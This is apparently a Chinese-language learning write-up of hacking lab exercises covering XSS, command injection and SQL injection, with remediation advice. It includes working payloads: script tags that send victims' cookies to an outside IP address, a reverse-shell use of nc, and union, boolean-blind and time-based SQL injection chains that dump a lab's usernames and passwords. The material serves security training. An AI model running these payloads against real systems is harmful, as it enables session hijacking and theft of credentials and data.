下一步看一下盗取`cookie`

payload

```html
</textarea><script>fetch('http://10.13.55.152:1234?cookie=' + btoa(document.cookie) );</script>
```

![image-20240413154102176.png](./images/75.webp)

卧槽，打进去等了好久，以为是有机器人自动模拟点击，没想到还需要我自己点，自己插自己？

再试一下，我们非预期的那个地方。

payload

```html
</td><script>fetch('http://10.13.55.152:1234?cookie=' + btoa(document.cookie) );</script>
```

emm，可以拿到，但是这个`cookie`是不对的。

# Command Injection

## Introduction

命令注入是指滥用应用程序的行为在操作系统上执行命令，使用与设备上运行应用程序相同的权限。例如，在以名为`joe`的用户身份运行的`web`服务器上实现命令注入将在该`joe`用户下执行命令，从而获得`joe`拥有的任何权限。

命令注入通常也称为“远程代码执行”（RCE），因为它能够在应用程序中远程执行代码。这些漏洞对攻击者来说往往是最有利可图的，因为这意味着攻击者可以直接与易受攻击的系统进行交互。例如，攻击者可以读取系统或用户文件、数据以及诸如此类的内容。

例如，能够滥用应用程序来执行命令`whoami`以列出应用程序正在运行的用户帐户将是命令注入的一个示例。

## Discovering Command Injection

这种命令注入的漏洞存在是因为，`PHP`、`Python`、`NodeJS`等语言开发的应用程序，需要传递数据或者在自己机器的操作系统上执行系统调用。例如，从字段中获取输入并搜索文件中的条目。

![image-20240413192027954.png](./images/76.webp)

这个代码就是一个命令注入漏洞的例子。

这个代码接受一个`$title`然后拼接到`$command`当中用`grep`在`songtitle.txt`中匹配这个变量，判断是否存在。

攻击者可以通过注入自己的命令让应用程序执行来滥用此应用程序。他们可以要求应用程序从更敏感的文件中读取数据，而不是使用grep在`songtitle.txt`中搜索条目。

无论应用程序使用何种编程语言，以这种方式滥用应用程序都是可能的。只要应用程序处理并执行它，就会导致命令注入。例如，下面的代码片段是一个用`Python`编写的应用程序。

![image-20240413192547363.png](./images/77.webp)

1. “flask”包用于设置web服务器
2. 使用`subproccess`包在设备上执行命令的函数
3. 我们在Web服务器中使用一个路由，该路由将执行所提供的任何内容。例如，要执行`whoami`，我们需要访问`http://flaskapp.thm/whoami`

## Exploiting Command Injection

我们可以用管道操作符`;`,`&`,`|`,`&&`,`||`来连接两个或者更多的命令，实现命令联合执行。

命令执行主要通过以下两种方式检查：

1. 盲指令注入
2. 详细命令注入

| **Method** | **Description** |
| --- | --- |
| Blind | This type of injection is where there is no direct output from the application when testing payloads. You will have to investigate the behaviours of the application to determine whether or not your payload was successful. |
| Verbose | This type of injection is where there is direct feedback from the application once you have tested a payload. For example, running the `whoami` command to see what user the application is running under. The web application will output the username on the page directly. |

### Detecting Blind Command Injection

盲指令注入是指发生指令注入时；但是，没有可见的输出，因此不会立即引起注意。例如，执行了一个命令，但web应用程序不输出任何消息。

对于这种类型的命令注入，我们需要使用会导致一些时间延迟的`poc`。例如，`ping`和`sleep`命令是测试的重要有效载荷。以`ping`为例，应用程序将根据您指定的`ping`次数挂起`x`秒。

检测盲命令注入的另一种方法是强制输出。这可以通过使用重定向运算符（如`>`）来完成。例如，我们可以告诉web应用程序执行诸如`whoami`之类的命令，并将其重定向到文件。然后，我们可以使用诸如`cat`之类的命令来读取这个新创建的文件的内容。

以这种方式测试命令注入通常很复杂，并且需要大量的实验，因为`Linux`和`Windows`之间的命令语法各不相同。
`curl`命令是测试命令注入的好方法。这是因为您可以使用`curl`向负载中的应用程序传递数据，也可以从负载中的一个应用程序中传递数据。以下面的代码片段为例，可以为应用程序提供一个简单的`curl`有效负载来进行命令注入。

```shell
curl http://vulnerable.app/process.php%3Fsearch%3DThe%20Beatles%3B%20whoami
```

### Detecting Verbose Command Injection

以这种方式检测命令注入可以说是这两种方法中最简单的方法。详细命令注入是指应用程序向您提供有关正在发生或正在执行的内容的反馈或输出。

例如，`ping`或`whoami`等命令的输出直接显示在web应用程序上。

Linux

| **Payload** | **Description** |
| --- | --- |
| whoami | See what user the application is running under. |
| ls | List the contents of the current directory. You may be able to find files such as configuration files, environment files (tokens and application keys), and many more valuable things. |
| ping | This command will invoke the application to hang. This will be useful in testing an application for blind command injection. |
| sleep | This is another useful payload in testing an application for blind command injection, where the machine does not have `ping` installed. |
| nc | Netcat can be used to spawn a reverse shell onto the vulnerable application. You can use this foothold to navigate around the target machine for other services, files, or potential means of escalating privileges. |

Windows

| **Payload** | **Description** |
| --- | --- |
| whoami | See what user the application is running under. |
| dir | List the contents of the current directory. You may be able to find files such as configuration files, environment files (tokens and application keys), and many more valuable things. |
| ping | This command will invoke the application to hang. This will be useful in testing an application for blind command injection. |
| timeout | This command will also invoke the application to hang. It is also useful for testing an application for blind command injection if the `ping` command is not installed. |

## Remediating Command Injection

可以通过多种方式防止命令注入。从在编程语言中尽量减少使用潜在危险的函数或库，到在不依赖用户输入的情况下过滤输入，无所不包。我在下面更详细地介绍了这些。下面的例子是PHP编程语言；然而，同样的原则可以扩展到许多其他语言。

在`PHP`语言当中能执行系统命令的危险函数主要包括：

- Exec
- Passthru
- System

以下面的代码片段为例，在此处，web应用程序将只接受和处理输入到表单中的数字，这意味着不会处理任何输入的命令，例如 whoami

![image-20240413195130663.png](./images/78.webp)

1. 该web应用程序将只接受特定的字符格式（数字 0-9）
2. 然后该web应用程序将继续执行这个全是数字的数据。

在默认情况下，类似的函数会接受字符串内容或者用户的数据输入，并将执行 在目标系统上被提供的任何内容，因此任何未经适当检查而使用这些函数的web应用程序都容易受到命令注入攻击的影响。

### **sanitisation**

清理web应用程序所使用的用户输入是防止命令注入的好方法。 这是指定用户可以提交的数据格式或类型的过程。 例如，可以指定仅接受数字数据或删除任何特殊字符（如 `>`、`&` 和`/`）的输入字段。

在下面的代码片段中，PHP 函数[filter_input](https://www.php.net/manual/en/function.filter-input.php)用于检查通过输入表单提交的任何数据是否为数字，如果不是数字，则视为无效输入。

![image-20240413195232544.png](./images/79.webp)

### Bypassing Filters

web应用程序可以采用多种技术来过滤和清理从用户输入中获取的数据，这些过滤器将限制你使用特定的有效载荷； 但是，我们可以滥用web应用程序背后的逻辑来绕过这些过滤器。

例如，web应用程序可能会去掉我们所使用的payload中的引号，我们此时可以尝试改用引号的十六进制值来替代payload中的引号；虽然最终使用的payload数据格式与预期的不同，但仍然可以得到该payload成功执行的对应结果。

![image-20240413195255401.png](./images/80.webp)

## Practical: Command Injection (Deploy)

太简单了，不写了。。。

# SQL Injection

SQL（结构化查询语言）注入，通常被称为`SQLi`，是一种对web应用程序数据库服务器的攻击，导致恶意查询被执行。当web应用程序使用未经正确验证的用户输入与数据库通信时，攻击者可能会窃取、删除或更改私人和客户数据，并将web应用程序身份验证方法攻击到私人或客户区域。这就是为什么`SQLi`是最古老的web应用程序漏洞之一，它也可能是最具破坏性的。

## In-Band SQLi

### In-Band SQLi

带回显的SQL 注入是最容易检测和利用的类型;带回显仅指用于利用漏洞并接收结果的相同通信方法，例如，在网站页面上发现 SQL 注入漏洞，然后能够将数据从数据库提取到同一页面。

### **Error-Based SQL Injection**

这种类型的 SQL 注入对于轻松获取有关数据库结构的信息最有用，因为来自数据库的错误消息直接打印到浏览器屏幕。这通常可用于枚举整个数据库。

### **Union-Based SQL Injection**

这种类型的注入利用 SQL UNION 运算符和 SELECT 语句将其他结果返回到页面。此方法是通过 SQL 注入漏洞提取大量数据的最常见方法。

### In-Band SQLi

```sql
https://website.thm/article?id=-1 union select 1,database(),3#

#sqli_one

https://website.thm/article?id=-1 union select 1,group_concat(table_name),3 from information_schema.tables where table_schema='sqli_one'#
#article,staff_users

https://website.thm/article?id=-1 union select 1,group_concat(column_name),3 from information_schema.columns where table_name='staff_users'#
#id,password,username

https://website.thm/article?id=-1 union select 1,group_concat(id,':',username,':',password),3 from staff_users#
#1:admin:p4ssword,2:martin:pa$$word,3:jim:work123

#THM{SQL_INJECTION_3840}
```

### Blind SQLi

与带回显 SQL 注入不同，我们可以直接在屏幕上看到攻击的结果，盲 SQLi 是指我们几乎没有得到任何反馈来确认注入的查询是否确实成功，这是因为错误消息已被禁用，但注入仍然有效。您可能会感到惊讶，我们只需要一点点反馈即可成功枚举整个数据库。

### **Authentication Bypass**

最直接的 Blind SQL 注入技术之一是绕过身份验证方法（如登录表单）。在这种情况下，我们对从数据库中检索数据不感兴趣;我们只想通过登录。

万能密码

### Blind SQLi-Boolean Based

基于布尔值的 SQL 注入是指我们从注入尝试中收到的响应，可以是真/假、是/否、开/关、1/0 或任何只能有两个结果的响应。该结果证实了我们的 SQL 注入有效负载是否成功。在第一次检查时，您可能会觉得这种有限的响应无法提供太多信息。不过，仅通过这两个响应，就可以枚举整个数据库结构和内容。

这个地方没法上脚本，真得需要自己手工盲注，差评。。。。。

这里只好仔细复习一下，手工盲注的过程。

```sql
#判断数据库长度
https://website.thm/checkuser?username=admin' and length(database())=10 --+
#经过二分多次查找，发现数据库长度是10

#判断数据库名
https://website.thm/checkuser?username=admin' and substr(database(),1,1)='s' --+

https://website.thm/checkuser?username=admin' and substr(database(),2,1)='q' --+

https://website.thm/checkuser?username=admin' and substr(database(),3,1)='l' --+

....

https://website.thm/checkuser?username=admin' and substr(database(),10,1)='e' --+
#sqli_three

#数据库各个表的长度
https://website.thm/checkuser?username=admin' and length((select table_name from information_schema.tables where table_schema='sqli_three' limit 0,1))=5 --+

#表名
https://website.thm/checkuser?username=admin' and substr((select table_name from information_schema.tables where table_schema='sqli_three' limit 0,1),1,1)='u' --+

https://website.thm/checkuser?username=admin' and substr((select table_name from information_schema.tables where table_schema='sqli_three' limit 0,1),2,1)='s' --+

...

https://website.thm/checkuser?username=admin' and substr((select table_name from information_schema.tables where table_schema='sqli_three' limit 0,1),5,1)='s' --+
#users

#列名
https://website.thm/checkuser?username=admin' and substr((select group_concat(column_name) from information_schema.columns where table_name='users'),1,1)='i' --+

https://website.thm/checkuser?username=admin' and substr((select group_concat(column_name) from information_schema.columns where table_name='users'),2,1)='d' --+

https://website.thm/checkuser?username=admin' and substr((select group_concat(column_name) from information_schema.columns where table_name='users'),3,1)=',' --+

https://website.thm/checkuser?username=admin' and substr((select group_concat(column_name) from information_schema.columns where table_name='users'),4,1)='p' --+

https://website.thm/checkuser?username=admin' and substr((select group_concat(column_name) from information_schema.columns where table_name='users'),5,1)='a' --+

....
#id,password,username

#直接查密码吧 太麻烦了。。。
https://website.thm/checkuser?username=admin' and substr((select group_concat(password) from users where username='admin'),1,1)='3' --+

https://website.thm/checkuser?username=admin' and substr((select group_concat(password) from users where username='admin'),2,1)='8' --+

#3845
```

### Blind SQLi - Time Based

基于布尔值的 SQL 注入是指我们从注入尝试中收到的响应，可以是真/假、是/否、开/关、1/0 或任何只能有两个结果的响应。该结果证实了我们的 SQL 注入有效负载是否成功。在第一次检查时，您可能会觉得这种有限的响应无法提供太多信息。不过，仅通过这两个响应，就可以枚举整个数据库结构和内容。

这里不知道为什么那个`if`的`poc`不行

```python
https://website.thm/analytics?referrer=admin123' UNION SELECT SLEEP(0.3),2 where database() like 'sqli_four%';--

#sqli_four
admin123' UNION SELECT SLEEP(5),2 from users where username like 'admin' and password like '4961';--
```

### Out-of-Band SQLi

带外(Out-of-Band) SQL 注入并不常见，因为它取决于数据库服务器上启用的特定功能或 Web 应用程序的业务逻辑，带外SQL注入攻击能根据 SQL 查询的结果进行某种外部网络调用。

带外SQL注入攻击可分为两种不同的通信渠道，其中一种将用于发起注入攻击，另一种则用于收集攻击结果。 例如，攻击渠道可能是通过 Web 请求，而数据收集渠道可能是通过监控 针对你所控制的服务器而发出的 HTTP/DNS 请求。

1. 攻击者使用SQL注入payload向存在SQLi漏洞的目标网站发出 Web 请求。
2. 目标网站对数据库进行 SQL 查询操作，相关的查询语句会加载攻击者所使用的payload。
3. 攻击者所使用的payload中另外还包含了一个请求，该请求会强制将 包含来自目标服务器数据库的数据的HTTP请求 返回到攻击机上。

### Remediation

**漏洞修复**

由于SQL 注入漏洞的影响力，开发人员可以通过遵循下面的一些建议来保护他们的 Web 应用程序免受侵害。

**预编译语句（使用参数化查询）：**

在预编译查询中，开发人员首先编写的是 SQL 查询语句，然后再将任何用户输入都添加为查询语句中的参数。 编写预编译语句可以确保 SQL 代码结构不发生变化，并且数据库也可以更好地区分查询和数据，使用预编译语句还将让你的代码看起来更简洁且更易于阅读。

**对外部输入进行验证：**

输入验证处理可以大大保护输入到 SQL 查询语句中的内容。 通过建立允许列表(白名单)可以将输入限制为仅允许某些字符串，或者通过使用编程语言中的字符串替换方法来过滤一些你允许的字符或不允许的字符。

**转义用户输入：**

允许用户输入包含诸如 `' " $ \` 之类的特殊字符可能会导致 SQL 查询中断，或者更糟糕的是 攻击者可通过输入这些字符以进行SQL注入攻击；转义用户输入的方法是在这些特殊字符前面加上反斜杠 (`\`) 字符，然后就能将这些字符作为常规字符串处理而不是作为特殊字符进行解析。
